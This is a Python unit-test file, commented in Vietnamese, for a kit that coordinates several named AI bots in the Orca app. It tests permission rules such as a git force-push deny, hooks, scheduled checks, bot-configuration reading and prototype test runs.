    def test_orca_gui_chu_bat_dau_bang_gach(self):
        f = self.tam / "tin.md"
        f.write_text("---\nloai: hoi\n---\nNội dung", encoding="utf-8")
        ra = orca_gui.doc_body_file(["send", "--body-file", str(f), "--subject", "--x"])
        self.assertEqual(ra[1], "--body=---\nloai: hoi\n---\nNội dung")
        self.assertEqual(ra[2], "--subject=--x")
        self.assertEqual(orca_gui.doc_body_file(["--to", "term_1"]), ["--to", "term_1"])

    def test_orca_gui_iso_cong_phut(self):
        from datetime import datetime
        luc = datetime(2026, 12, 16, 9, 0).astimezone()
        ra = orca_gui.thay_gio(["--by", "{ISO+15}"], luc)[1]
        self.assertTrue(ra.startswith("2026-12-16T09:15:00"))
        self.assertRegex(ra, r"[+-]\d{2}:\d{2}$|Z$")

    # ---- V2, V3: sổ câu hỏi, hook Stop, kiểm treo
    def test_so_cau_hoi_va_hook_stop(self):
        so = self.tam / "CAU-HOI-MO.json"
        rc, _ = im_lang(so_cau_hoi.main, ["--so", str(so), "mo", "--bot", "vision", "--cau", "OTP sai 5 lần thì khoá?"])
        self.assertEqual(rc, 0)
        d = so_cau_hoi.doc(so)
        self.assertEqual(d["cau"][0]["ma"], "C1")
        self.assertEqual(so_cau_hoi.ly_do_chan(d, ""), "")                     # không biết lời mới: không chặn
        self.assertIn("C1", so_cau_hoi.ly_do_chan(d, "2999-01-01T00:00:00+00:00"))  # anh vừa nhắn, chưa đối chiếu
        im_lang(so_cau_hoi.main, ["--so", str(so), "tra", "--ma", "C1", "--cau-anh", "khoá 15 phút"])
        self.assertIn("chưa chuyển", so_cau_hoi.ly_do_chan(so_cau_hoi.doc(so)))
        self.assertTrue(kiem_treo.cau_chua_chuyen(so))
        im_lang(so_cau_hoi.main, ["--so", str(so), "chuyen", "--ma", "C1"])
        self.assertEqual(so_cau_hoi.ly_do_chan(so_cau_hoi.doc(so), "2999-01-01T00:00:00+00:00"), "")
        # hook Stop: in block khi còn câu đã trả mà chưa chuyển; không chặn lần hai trong cùng lượt
        im_lang(so_cau_hoi.main, ["--so", str(so), "mo", "--bot", "karen", "--cau", "Ghi lô 3?"])
        im_lang(so_cau_hoi.main, ["--so", str(so), "tra", "--ma", "C2", "--cau-anh", "ok"])
        _, ra = im_lang(hook_quyen.dung_jarvis, {}, ["--so", str(so)])
        self.assertEqual(json.loads(ra)["decision"], "block")
        _, ra = im_lang(hook_quyen.dung_jarvis, {"stop_hook_active": True}, ["--so", str(so)])
        self.assertEqual(ra, "")

    def test_luc_loi_moi_bo_qua_ket_qua_cong_cu(self):
        t = self.tam / "phien.jsonl"
        t.write_text("\n".join(json.dumps(x) for x in [
            {"type": "user", "timestamp": "2026-12-16T02:00:00Z", "message": {"content": "anh trả lời: khoá 15 phút"}},
            {"type": "user", "timestamp": "2026-12-16T02:05:00Z",
             "message": {"content": [{"type": "tool_result", "content": "ok"}]}},
        ]), encoding="utf-8")
        self.assertEqual(hook_quyen.luc_loi_moi(str(t)), "2026-12-16T02:00:00+00:00")

    def test_kiem_treo_phieu_jarvis_chua_tra(self):
        viec = self.tam / "viec" / "2026-12-16-push"
        viec.mkdir(parents=True)
        (viec / "KE-HOACH.md").write_text("# Kế hoạch\n", encoding="utf-8")
        p = viec / "01-jarvis-den-vision.md"
        p.write_text("---\nphieu: 01\ntu: jarvis\nden: vision\nloai: dieu-phoi\n---\nPush", encoding="utf-8")
        cu = time_now() - 30 * 60
        os.utime(p, (cu, cu))
        self.assertEqual(kiem_treo.viec_dang_mo(self.tam), [viec])
        self.assertEqual(len(kiem_treo.phieu_treo([viec], 20)), 1)
        (viec / "02-vision-den-jarvis.md").write_text("---\nphieu: 02\ntu: vision\nden: jarvis\ntra_loi_phieu: 01\n"
                                                      "trang_thai: xong\n---\n", encoding="utf-8")
        self.assertEqual(kiem_treo.phieu_treo([viec], 20), [])
        (viec / "KE-HOACH.md").write_text("# Kế hoạch\nđóng lúc 2026-12-16 10:00\n", encoding="utf-8")
        self.assertEqual(kiem_treo.viec_dang_mo(self.tam), [])

    def test_kiem_xong_can_bang_chung(self):
        kh = self.tam / "KE-HOACH.md"
        kh.write_text("# x\n## Xong khi\n- [x] PRD ĐẠT · bằng chứng: cham/v3.yaml\n- [ ] Karen ghi sổ · bằng chứng:\n",
                      encoding="utf-8")
        self.assertEqual(len(kiem_treo.kiem_xong(kh)), 1)
        kh.write_text("# x\n## Xong khi\n- [x] PRD ĐẠT · bằng chứng: cham/v3.yaml\n- [x] Karen ghi sổ · bằng chứng:\n",
                      encoding="utf-8")
        self.assertIn("chưa có bằng chứng", kiem_treo.kiem_xong(kh)[0])
        kh.write_text("# x\n", encoding="utf-8")
        self.assertTrue(kiem_treo.kiem_xong(kh))
        mau = (GOC / "bots/jarvis/skills/jarvis-nhan-viec/SKILL.md").read_text(encoding="utf-8")
        self.assertIn("## Xong khi", mau)

    # ---- V5–V7: hỏi quyền nền, pane chờ anh
    def test_dem_hoi_nen_va_cho_anh_vao_pane(self):
        bh = self.tam / "bh"
        im_lang(hook_quyen.dem_hoi, {"tool_name": "Bash", "tool_input": {"command": "orca bot item list"}},
                ["--bai-hoc", str(bh), "--bot", "pepper_potts"])
        t = self.tam / "t.jsonl"
        t.write_text("{}", encoding="utf-8")
        im_lang(hook_quyen.dem_hoi, {"tool_name": "Bash", "tool_input": {"command": "npm i"}, "transcript_path": str(t)},
                ["--bai-hoc", str(bh), "--bot", "vision", "--pane"])
        cs = [json.loads(x)["chi_so"] for x in (bh / "su-kien.jsonl").read_text(encoding="utf-8").splitlines()]
        self.assertEqual(cs, ["hoi-quyen-nen", "hoi-quyen", "cho-anh-vao-pane"])
        for c in ("hoi-quyen-nen", "cho-anh-vao-pane", "treo-phut", "so-tang"):
            self.assertIn(c, ghi_su_kien.CHI_SO)

    def test_lenh_orca_kieu_look_around_chay_ngoai_sandbox(self):
        self.assertIn('"${ORCA_CLI_COMMAND:-orca}" *', cai_dat.lenh_ngoai_sandbox())

    def test_nhac_tat_look_around(self):
        nha = self.tam / "pp"
        nha.mkdir()
        (nha / "bot.json").write_text(json.dumps({"lookAround": {"on": True}}), encoding="utf-8")
        hs = {"quyen": {"tat_look_around": ["pepper_potts"]}}
        kin = self.tam / "home-trong"   # kit 1.13.1: không đọc profile-state.db thật của máy chạy test
        self.assertTrue(orca_bot.kiem_look_around(hs, "pepper_potts", nha, home=kin))
        self.assertIsNone(orca_bot.kiem_look_around(hs, "jarvis", nha, home=kin))
        (nha / "bot.json").write_text(json.dumps({"lookAround": {"on": False}}), encoding="utf-8")
        self.assertIsNone(orca_bot.kiem_look_around(hs, "pepper_potts", nha, home=kin))

    def test_danh_sach_co_lenh_doc_va_cam_push_force(self):
        khoi = quyen.khoi_quyen("danh_sach", [self.tam], [], [], [], vai="bot_prism")
        allow, deny = khoi["permissions"]["allow"], khoi["permissions"]["deny"]
        self.assertTrue(any("git status" in x for x in allow))
        self.assertTrue(any("git switch" in x for x in allow))
        self.assertTrue(any("--force" in x for x in deny))
        khoi2 = quyen.khoi_quyen("danh_sach", [self.tam], [], [], [], vai="vision")
        self.assertFalse(any("git switch" in x for x in khoi2["permissions"]["allow"]))

    # ---- V8, V9: Vision push có phạm vi
    def test_vision_push_dung_kho_dung_nhanh(self):
        repo = self.tam / "prism"
        repo.mkdir()
        hs = {"du_an": "x", "thu_muc": {"phase0": self.tam.as_posix(), "repo_prism": repo.as_posix()},
              "quyen_vision": {"push": ["repo_prism"]}}
        lenh = cai_dat.lenh_push_vision(hs)
        self.assertIn(f"git -C {repo.resolve().as_posix()} push origin docs/*", lenh)
        self.assertFalse(any("--force" in x for x in lenh))
        self.assertIn("Được push", cai_dat.mo_ta_quyen_vision(hs))
        self.assertIn("Không được push", cai_dat.mo_ta_quyen_vision({"du_an": "x"}))
        self.assertEqual(cai_dat.lenh_push_vision({"du_an": "x"}), [])

    def test_url_https(self):
        self.assertEqual(cai_dat.url_https("git" + "@github.com:a/b.git"), "https://github.com/a/b.git")
        self.assertEqual(cai_dat.url_https("ssh://git" + "@host.vn:2222/a/b.git"), "https://host.vn/a/b.git")
        self.assertEqual(cai_dat.url_https("https://github.com/a/b.git"), "")

    # ---- V10–V13: luật, ngưỡng phiên
    def test_luat_chung_110(self):
        luat = (GOC / "guidelines/luat-chung.md").read_text(encoding="utf-8")
        for chu in ("Tiền đề", "23.", "24."):
            self.assertIn(chu, luat)
        nguong = cai_dat.mo_ta_nguong({"du_an": "x"}, "vision")
        self.assertIn("chỉ kiểm lúc nhận phiếu mới", nguong)
        self.assertIn("không xin phiên giữa chừng", nguong)

    def test_dinh_tuyen_de_xuat_ux(self):
        bang = (GOC / "bots/jarvis/skills/jarvis-nhan-viec/bang-dinh-tuyen.yaml").read_text(encoding="utf-8")
        self.assertIn("de-xuat-ux", bang)

    # ---- V14: lưu ý gọn đầu phiên
    def test_luu_y_gon_va_bo_dong_da_thanh_luat(self):
        bh = self.tam / "bh"
        bh.mkdir()
        dong = ["| Ngày | Tình huống | Bài học | Đã thành luật ở đâu |", "|---|---|---|---|",
                "| 10/12/2026 | x | Đã thành luật rồi. | luật chung 21 |"]
        dong += [f"| {d:02d}/12/2026 | t | Bài học số {d} rất dài " + "chữ " * 60 + ". Câu hai. | Chưa |"
                 for d in range(1, 10)]
        (bh / "vision.md").write_text("\n".join(dong), encoding="utf-8")
        ra = luu_y.in_luu_y(bh, "vision")
        dong_ra = [x for x in ra.splitlines() if x.startswith("- ")]
        self.assertLessEqual(len(dong_ra), luu_y.SO_DONG)
        self.assertLessEqual(sum(len(x) for x in dong_ra), luu_y.TRAN_KY_TU)
        self.assertTrue(dong_ra[0].startswith("- 09/12"))                 # mới nhất trước
        self.assertNotIn("Đã thành luật rồi", ra)
        self.assertTrue(all(len(x) <= luu_y.KY_TU_DONG + 12 for x in dong_ra))
        self.assertEqual(luu_y.in_luu_y(bh, "karen"), "")                 # không có file: không in gì
        (bh / "dum-e-prototype-builder.md").write_text(
            "- [đề xuất 15/12/2026] Tình huống: ghi đè v30. Đề xuất: Script dựng ghi ra tên tạm rồi mới đổi tên.\n",
            encoding="utf-8")
        self.assertIn("Script dựng ghi ra tên tạm", luu_y.in_luu_y(bh, "dum_e"))

    def test_hook_luu_y_va_stop_trong_settings(self):
        khoi = quyen.khoi_quyen("sandbox", [self.tam], [], [], [], lenh_luu_y="x --luu-y", lenh_dung="x --dung-jarvis")
        self.assertIn("SessionStart", khoi["hooks"])
        self.assertIn("Stop", khoi["hooks"])

    # ---- nhóm 7, 8
    def test_kiem_noi_phien_gio_lech(self):
        f = self.tam / "phieu.md"
        f.write_text("---\ntao_luc: 2026-12-16 09:00\n---\n", encoding="utf-8")
        from datetime import datetime
        dung = datetime(2026, 12, 16, 9, 2).timestamp()
        self.assertEqual(kiem_noi_phien.kiem_gio(f.read_text(encoding="utf-8"), dung), "")
        self.assertIn("lệch", kiem_noi_phien.kiem_gio(f.read_text(encoding="utf-8"), dung + 3600))

    def test_phien_ban_110(self):
        self.assertIn("## 1.10", (GOC / "CHANGELOG.md").read_text(encoding="utf-8"))


class TestKit1101(unittest.TestCase):
    """Kit 1.10.1: hai lỗi cài trên máy Windows (16/12/2026)."""

    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tam)

    def test_phien_ban(self):
        self.assertIn("## 1.10.1", (GOC / "CHANGELOG.md").read_text(encoding="utf-8"))
        self.assertGreater(phien_ban.so("1.10.1"), phien_ban.so("1.10"))

    # ---- lỗi 1: bước cài gọi ghi (chỉ có ở bước kiểm) khi hồ sơ bật push cho Vision/Jarvis
    def test_cai_khi_bat_push_vision_va_jarvis(self):
        p0, repo, home = self.tam / "phase0", self.tam / "prism", self.tam / "home"
        for d in (p0, repo):
            d.mkdir()
        subprocess.run(["git", "init", "-q", repo.as_posix()], check=True)
        subprocess.run(["git", "-C", repo.as_posix(), "remote", "add", "origin", "git" + "@host.vn:a/prism.git"],
                       check=True)
        kho_jv = p0 / "kho-jarvis"
        kho_jv.mkdir()
        subprocess.run(["git", "init", "-q", kho_jv.as_posix()], check=True)
        subprocess.run(["git", "-C", kho_jv.as_posix(), "remote", "add", "origin", "https://github.com/a/j.git"],
                       check=True)
        hs = self.tam / "ho-so" / "du-an-gia.yaml"
        hs.parent.mkdir()
        hs.write_text(
            "du_an: du-an-gia\nten_hien_thi: Dự án giả\nco_prism: false\n"
            f"thu_muc:\n  phase0: '{p0.as_posix()}'\n  repo_prism: '{repo.as_posix()}'\n"
            "bot_bat:\n  vision: true\n  jarvis: true\n  karen: true\n"
            "quyen_vision:\n  push: [repo_prism]\nquyen_jarvis:\n  push: [kho-jarvis]\n", encoding="utf-8")
        rc, ra = im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home)])
        self.assertEqual(rc, 0, ra)
        self.assertIn("remote set-url origin https://host.vn/a/prism.git", ra)   # SSH → nhắc đổi
        self.assertIn("remote HTTPS (https://github.com/a/j.git)", ra)

    # ---- lỗi 2: Orca trên Windows lưu cấu hình bot trong profile-state.db
    def tao_db(self, home: Path, bang_sql: str, dong: list[tuple]) -> Path:
        db = home / "AppData" / "Roaming" / "orca" / "profiles" / "local-default" / "profile-state.db"
        db.parent.mkdir(parents=True)
        cn = sqlite3.connect(db)
        cn.execute(bang_sql)
        so_cot = bang_sql.count(",") + 1
        cn.executemany(f"INSERT INTO t VALUES ({','.join('?' * so_cot)})", dong)
        cn.commit()
        cn.close()
        return db

    def test_tim_profile_db_windows(self):
        home = self.tam / "home"
        db = self.tao_db(home, "CREATE TABLE t (k TEXT, v TEXT)", [])
        self.assertIn(db, orca_bot.tim_profile_db(home))

    def test_doc_db_kieu_khoa_gia_tri(self):
        home = self.tam / "home"
        bots = {"bots": [{"id": "b1", "name": "Jarvis", "permissionMode": "auto", "lookAround": {"on": True}},
                         {"id": "b2", "name": "Pepper Potts", "permissionMode": "ask", "lookAround": {"on": False}}]}
        db = self.tao_db(home, "CREATE TABLE t (k TEXT, v TEXT)", [("ui", "{}"), ("bots", json.dumps(bots))])
        hs = {"quyen": {"auto_mode": ["jarvis"], "tat_look_around": ["pepper_potts", "jarvis"]}}
        cj = orca_bot.doc_cau_hinh_bot(None, "Jarvis", home)
        self.assertIsNone(orca_bot.kiem_che_do_quyen(hs, "jarvis", None, cj))
        self.assertIn("Look around đang bật", orca_bot.kiem_look_around(hs, "jarvis", None, cj))
        cp = orca_bot.doc_cau_hinh_bot(None, "Pepper Potts", dbs=[db])
        self.assertIsNone(orca_bot.kiem_look_around(hs, "pepper_potts", None, cp))

    def test_doc_db_kieu_cot_va_json_long_nhau(self):
        home = self.tam / "home"
        self.tao_db(home, "CREATE TABLE t (id TEXT, name TEXT, config TEXT)",
                    [("b1", "Jarvis", json.dumps({"permission_mode": "auto", "look_around": {"enabled": False}}))])
        cj = orca_bot.doc_cau_hinh_bot(None, "jarvis", home)
        self.assertEqual(orca_bot.lay_che_do(cj), "auto")
        self.assertIs(orca_bot.lay_look_around(cj), False)

    def test_db_uu_tien_hon_bot_json(self):
        home, nha = self.tam / "home", self.tam / "bots" / "jarvis"
        nha.mkdir(parents=True)
        (nha / "bot.json").write_text(json.dumps({"name": "Jarvis", "permissionMode": "ask"}), encoding="utf-8")
        self.tao_db(home, "CREATE TABLE t (k TEXT, v TEXT)",
                    [("bots", json.dumps({"jarvis": {"permissionMode": "auto"}}))])
        self.assertEqual(orca_bot.lay_che_do(orca_bot.doc_cau_hinh_bot(nha, "Jarvis", home)), "auto")
        # không có db: dùng bot.json
        self.assertEqual(orca_bot.lay_che_do(orca_bot.doc_cau_hinh_bot(nha, "Jarvis", self.tam / "khac")), "ask")

    def test_khong_doc_duoc_thi_bao_khong_xac_dinh(self):
        home = self.tam / "home"
        db = home / "AppData" / "Roaming" / "orca" / "profiles" / "local-default" / "profile-state.db"
        db.parent.mkdir(parents=True)
        db.write_bytes(b"khong phai sqlite")
        hs = {"quyen": {"auto_mode": ["jarvis"], "tat_look_around": ["jarvis"]}}
        cj = orca_bot.doc_cau_hinh_bot(None, "Jarvis", home)
        self.assertIsNone(cj)
        self.assertIn("không xác định", orca_bot.kiem_che_do_quyen(hs, "jarvis", None, cj))
        self.assertIn("không xác định", orca_bot.kiem_look_around(hs, "jarvis", None, cj))
        self.assertNotIn("đang để quyền", orca_bot.kiem_che_do_quyen(hs, "jarvis", None, cj))

    def test_da_doc_khong_thay_thi_khong_doc_lai_may_that(self):
        # kit 1.13.1: cấu hình None (đã đọc, không nguồn nào cho biết) không được đọc lại ở thư mục nhà thật;
        # máy có Orca thật (Jarvis đang auto) từng làm hai test đỏ và --profile-db hỏng bị bỏ qua lặng lẽ
        home = self.tam / "home"
        self.tao_db(home, "CREATE TABLE t (k TEXT, v TEXT)",
                    [("bots", json.dumps({"jarvis": {"permissionMode": "auto", "lookAround": {"on": False}}}))])
        hs = {"quyen": {"auto_mode": ["jarvis"], "tat_look_around": ["jarvis"]}}
        from unittest import mock
        moi_truong = {k: v for k, v in os.environ.items() if k not in ("APPDATA", "XDG_CONFIG_HOME")}
        with mock.patch.object(orca_bot.Path, "home", return_value=home), \
                mock.patch.dict(os.environ, moi_truong, clear=True):
            self.assertIn("không xác định", orca_bot.kiem_che_do_quyen(hs, "jarvis", None, None))
            self.assertIn("không xác định", orca_bot.kiem_look_around(hs, "jarvis", None, None))
            self.assertIsNone(orca_bot.kiem_che_do_quyen(hs, "jarvis", None))            # chưa đọc: tự đọc
        self.assertIsNone(orca_bot.kiem_look_around(hs, "jarvis", None, home=home))

    def test_orca_bot_main_doc_db(self):
        p0, home, bots = self.tam / "phase0", self.tam / "home", self.tam / "orca-bots"
        p0.mkdir()
        hs = self.tam / "du-an-gia.yaml"
        hs.write_text("du_an: du-an-gia\nten_hien_thi: Dự án giả\nco_prism: false\n"
                      f"thu_muc:\n  phase0: '{p0.as_posix()}'\nbot_bat:\n  jarvis: true\norca_bot: [jarvis]\n",
                      encoding="utf-8")
        nha = bots / "jarvis"
        nha.mkdir(parents=True)
        (nha / "bot.json").write_text(json.dumps({"id": "jarvis", "name": "Jarvis"}), encoding="utf-8")
        db = self.tao_db(self.tam / "x", "CREATE TABLE t (k TEXT, v TEXT)",
                         [("bots", json.dumps([{"name": "Jarvis", "permissionMode": "auto"}]))])
        rc, ra = im_lang(orca_bot.main, ["--ho-so", str(hs), "--thu-muc-bots", str(bots), "--home", str(home),
                                         "--profile-db", str(db)])
        self.assertEqual(rc, 0, ra)
        self.assertNotIn("Approve for me", ra)


class TestKit111NhipKiem(unittest.TestCase):
    """Kit 1.11 (anh chốt 16/12/2026): nhịp kiểm treo mỗi giờ + hẹn một lần 25 phút sau mỗi phiếu, đều có precheck."""

    def test_phien_ban(self):
        self.assertIn("## 1.11", (GOC / "CHANGELOG.md").read_text(encoding="utf-8"))

    def test_nhip_moi_gio_co_precheck(self):
        lenh = orca_bot.lenh_nhip_kiem({}, Path("/x/ho-so.yaml"))
        self.assertIn('--trigger "0 8-22 * * *"', lenh)
        self.assertIn("Kiểm treo mỗi giờ", lenh)
        self.assertNotIn("*/15", lenh)
        self.assertIn("kiem_treo.py --ho-so", lenh.split("--precheck")[1])

    def test_lenh_kiem_phieu_mot_lan_co_precheck(self):
        lenh = cai_dat.lenh_kiem_phieu(Path("/x/ho-so.yaml"))
        self.assertIn('--once --by "{ISO+25}"', lenh)
        self.assertIn("--precheck", lenh)
        self.assertIn("kiem_treo.py --ho-so", lenh)
        self.assertIn("orca_gui.py automations create --bot Jarvis", lenh)

    def test_claude_md_jarvis_co_lenh_kiem_phieu(self):
        tam = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tam)
        hs = {"du_an": "x", "ten_hien_thi": "X", "thu_muc": {"phase0": tam.as_posix()}, "bot_bat": {"jarvis": True}}
        md = cai_dat.sinh_tu_mau(GOC / "bots/jarvis/CLAUDE.md", hs, tam / "hs.yaml", "jarvis", tam)
        self.assertNotIn("{{LENH_KIEM_PHIEU}}", md)
        self.assertIn('--once --by "{ISO+25}"', md)
        skill = (GOC / "bots/jarvis/skills/jarvis-dieu-phoi/SKILL.md").read_text(encoding="utf-8")
        self.assertNotIn("{ISO+10}", skill)
        self.assertNotIn("Kiểm treo 15 phút", skill)


kiem_chay = nap("kiem_chay", GOC / "kit/kiem_chay.py")


class TestKit112DumE(unittest.TestCase):
    """Kit 1.12 (anh chốt 16/12/2026): Dum-E lên Opus, giữ phiên theo nguyên mẫu, kiểm hai tầng chạy song song."""

    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tam)
        self.proto = self.tam / "proto"
        self.kiem = self.proto / "viec-a" / "kiem"
        self.kiem.mkdir(parents=True)
        (self.tam / "p0").mkdir()
        self.hs = self.tam / "hs.yaml"
        self.hs.write_text(f"du_an: x\nten_hien_thi: X\nthu_muc:\n  phase0: {(self.tam / 'p0').as_posix()}\n"
                           f"prototype:\n  thu_muc: {self.proto.as_posix()}\n", encoding="utf-8")

    def ca(self, ten: str, nhan: str | None, than: str = "print('xong')"):
        dau = f"# kiem: {nhan}\n" if nhan is not None else ""
        (self.kiem / ten).write_text(f"{dau}import sys\n{than}\n", encoding="utf-8")

    def test_phien_ban(self):
        self.assertIn("## 1.12", (GOC / "CHANGELOG.md").read_text(encoding="utf-8"))

    def test_dum_e_opus_nguong_opus(self):
        self.assertEqual(cai_dat.MODEL_MAC_DINH["dum_e"], "opus")
        self.assertEqual(cai_dat.nguong_phien({"du_an": "x"}, "dum_e"), (600, 800))
        self.assertIn("dum_e: opus", (GOC / "profiles/_mau/ho-so-du-an.yaml").read_text(encoding="utf-8"))

    def test_doc_nhan_va_chon_theo_vung(self):
        self.ca("smoke.py", "tang=smoke; nhan=chung; co=1366,1440")
        self.ca("nt_a.py", "tang=vung; nhan=tao-tenant")
        self.ca("nt_b.py", "tang=vung; nhan=trang-tenant,huong-dan; co=1440")
        self.ca("hq.py", "tang=day-du; nhan=hoi-quy; co=1366,1440")
        self.ca("lib.py", None)
        ca, khong = kiem_chay.tim_ca(self.kiem)
        self.assertEqual([f.name for f in khong], ["lib.py"])
        ten = lambda ds: sorted(c.file.name for c in ds)
        self.assertEqual(ten(kiem_chay.chon(ca, {"huong-dan"}, False, set())), ["nt_b.py", "smoke.py"])
        self.assertEqual(len(kiem_chay.chon(ca, set(), True, set())), 4)
        self.assertEqual(ten(kiem_chay.chon(ca, set(), False, {"hq.py"})), ["hq.py"])
        smoke = next(c for c in ca if c.file.name == "smoke.py")
        self.assertEqual(kiem_chay.co_chay(smoke, [], False), [1366])        # vòng dựng: một cỡ
        self.assertEqual(kiem_chay.co_chay(smoke, [], True), [1366, 1440])   # vòng cuối: mọi cỡ
        self.assertEqual(kiem_chay.co_chay(smoke, [375], True), [375])

    def test_chay_song_song_ghi_tom_tat(self):
        self.ca("smoke.py", "tang=smoke; co=1440", "print('co', sys.argv[1]); print('ĐẠT 3/3')")
        self.ca("nt_b.py", "tang=vung; nhan=huong-dan", "print('LỆCH ca 2: nút không phản hồi')")
        self.ca("nt_c.py", "tang=vung; nhan=khac", "raise SystemExit(3)")
        rc, ra = im_lang(kiem_chay.main, [str(self.kiem), "--ho-so", str(self.hs), "--nhan", "huong-dan"])
        self.assertEqual(rc, 1)
        self.assertIn("1/2 lượt đạt", ra)
        self.assertIn("LỆCH nt_b.py @1440", ra)
        self.assertNotIn("nt_c.py", ra)                                       # ngoài vùng chạm: không chạy
        self.assertIn("co 1440", (self.kiem / "out" / "smoke_1440.txt").read_text(encoding="utf-8"))
        self.assertIn("| nt_b.py | vung | 1440 | Lệch", (self.kiem / "out" / "tom-tat.md").read_text(encoding="utf-8"))
        rc, _ = im_lang(kiem_chay.main, [str(self.kiem), "--ho-so", str(self.hs), "--chi", "smoke.py"])
        self.assertEqual(rc, 0)

    def test_het_gio_va_ma_thoat(self):
        self.ca("cham.py", "tang=smoke; nhan=bat-buoc", "import time; time.sleep(5)")
        html = self.kiem / "a_v1.html"
        html.write_text("<p>a", encoding="utf-8")
        rc, ra = im_lang(kiem_chay.main, [str(self.kiem), "--ho-so", str(self.hs), "--file", str(html), "--day-du",
                                          "--het-gio", "1"])
        self.assertEqual(rc, 1)
        self.assertIn("hết giờ", (self.kiem / "out" / "cham_1440.txt").read_text(encoding="utf-8"))

    def test_chan_thu_muc_ngoai_du_an_va_thieu_che_do(self):
        ngoai = self.tam / "ngoai"
        ngoai.mkdir()
        rc, ra = im_lang(kiem_chay.main, [str(ngoai), "--ho-so", str(self.hs), "--day-du"])
        self.assertEqual(rc, 2)
        self.assertIn("ngoài folder dự án", ra)
        rc, _ = im_lang(kiem_chay.main, [str(self.kiem), "--ho-so", str(self.hs)])
        self.assertEqual(rc, 2)

    def test_kiem_chay_ngoai_sandbox_va_hook(self):
        p = (cai_dat.KIT / "kit" / "kiem_chay.py").as_posix()
        self.assertIn(f"python3 {p} *", cai_dat.lenh_ngoai_sandbox())
        self.assertTrue(hook_quyen.danh_gia(f"python3 {hook_quyen.KIT_GOC}/kit/kiem_chay.py /x/kiem --ho-so h --day-du"))

    def test_skill_va_luat_noi_ve_nguyen_mau(self):
        doc_ = lambda r: (GOC / r).read_text(encoding="utf-8")
        self.assertIn("prototype:", doc_("bots/dum-e-prototype-builder/skills/dume-hop-dong-dung/mau-hop-dong-dung.md"))
        self.assertIn("cùng `prototype:`", doc_("bots/vision/skills/vision-giao-prototype/SKILL.md"))
        self.assertIn("kiem_chay.py", doc_("bots/dum-e-prototype-builder/skills/dume-tu-nghiem-thu/SKILL.md"))
        self.assertIn("--day-du", doc_("bots/vision/skills/vision-giao-prototype/SKILL.md"))
        self.assertIn("TRANG-THAI-LUU.md", doc_("bots/dum-e-prototype-builder/CLAUDE.md"))
        self.assertIn("cùng một nguyên mẫu", doc_("guidelines/luat-chung.md"))


class TestKit113BanDoAnhHuong(unittest.TestCase):
    """Kit 1.13 (anh chốt 16/12/2026): Vision ghi bản đồ ảnh hưởng vào hợp đồng, Dum-E cập nhật ca kiểm trước khi dựng."""

    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tam)
        self.goc = (DL / "dum-e/hop-dong-dat.md").read_text(encoding="utf-8")

    def kiem(self, bang: str):
        p = self.tam / "hd.md"
        p.write_text(self.goc.replace("## Bản đồ ảnh hưởng\n\nKhông có.", "## Bản đồ ảnh hưởng\n\n" + bang), encoding="utf-8")
        return kiem_hop_dong.kiem(*kiem_hop_dong.doc(p))

    def test_phien_ban(self):
        # từ 1.13 trở lên (không ghim đúng số: 1.10, 1.10.1, 1.11, 1.13 đều ghim, bản sau nào cũng phải sửa test)
        self.assertGreaterEqual(phien_ban.so((GOC / "VERSION").read_text(encoding="utf-8").strip()), phien_ban.so("1.13"))
        self.assertIn("## 1.13", (GOC / "CHANGELOG.md").read_text(encoding="utf-8"))

    def test_bang_hop_le(self):
        loi, cb = self.kiem("| Nhãn | Loại | Đổi gì | Luồng |\n|---|---|---|---|\n"
                            "| trang-tenant | đổi kỳ vọng | dưới 1440 px thanh giỏ thu thành nút | L1 |\n"
                            "| tao-tenant | giữ nguyên | dùng chung thanh giỏ | L2 |\n")
        self.assertEqual(loi, [])
        self.assertEqual(cb, [])

    def test_loai_sai_va_thieu_doi_gi(self):
        loi, cb = self.kiem("| Nhãn | Loại | Đổi gì | Luồng |\n|---|---|---|---|\n"
                            "| trang-tenant | đổi kỳ vọng |  | L1 |\n"
                            "| Trang Tạo | có thể | x | L2 |\n")
        noi = " | ".join(loi)
        self.assertIn("đổi kỳ vọng thì ghi đổi gì", noi)
        self.assertIn("cột Loại phải là", noi)
        self.assertTrue(any("viết thường gạch nối" in x for x in cb), cb)

    def test_muc_cu_van_nhan_kem_canh_bao(self):
        p = self.tam / "cu.md"
        p.write_text(self.goc.replace("## Bản đồ ảnh hưởng", "## Luồng bị ảnh hưởng"), encoding="utf-8")
        loi, cb = kiem_hop_dong.kiem(*kiem_hop_dong.doc(p))
        self.assertEqual(loi, [])
        self.assertTrue(any("mục cũ" in x for x in cb), cb)

    def test_mau_va_skill(self):
        doc_ = lambda r: (GOC / r).read_text(encoding="utf-8")
        mau = doc_("bots/dum-e-prototype-builder/skills/dume-hop-dong-dung/mau-hop-dong-dung.md")
        self.assertIn("## Bản đồ ảnh hưởng", mau)
        self.assertNotIn("## Luồng bị ảnh hưởng", mau)
        self.assertIn("Bước 1b", doc_("bots/dum-e-prototype-builder/skills/dume-hop-dong-dung/SKILL.md"))
        vision = doc_("bots/vision/skills/vision-giao-prototype/SKILL.md")
        self.assertIn("Thành phần dùng chung", vision)
        self.assertIn("đổi kỳ vọng", vision)
        self.assertIn("Ảnh hưởng em thấy thêm", doc_("bots/dum-e-prototype-builder/skills/dume-tu-nghiem-thu/SKILL.md"))


class TestKit115BriefTheoLuong(unittest.TestCase):
    """Kit 1.15 (anh chốt 17/12/2026): brief theo luồng cho PRISM ở máy khác, thư mục solution-brief/<luồng>/."""

    def doc(self, r: str) -> str:
        return (GOC / r).read_text(encoding="utf-8")

    def test_phien_ban(self):
        self.assertGreaterEqual(phien_ban.so(self.doc("VERSION").strip()), phien_ban.so("1.15"))   # không ghim đúng số
        self.assertIn("## 1.15", self.doc("CHANGELOG.md"))

    def test_dinh_tuyen_luong_review_ok(self):
        bang = dinh_tuyen.doc_yaml(GOC / "bots/jarvis/skills/jarvis-nhan-viec/bang-dinh-tuyen.yaml")
        for cau in ("luồng đăng ký trên prototype anh review ok rồi",
                    "viết solution brief luồng danh sách theo prototype v36",
                    "soạn solution-brief cho luồng này"):
            kq = dinh_tuyen.dinh_tuyen(cau, bang, {})
            self.assertTrue(kq, cau)
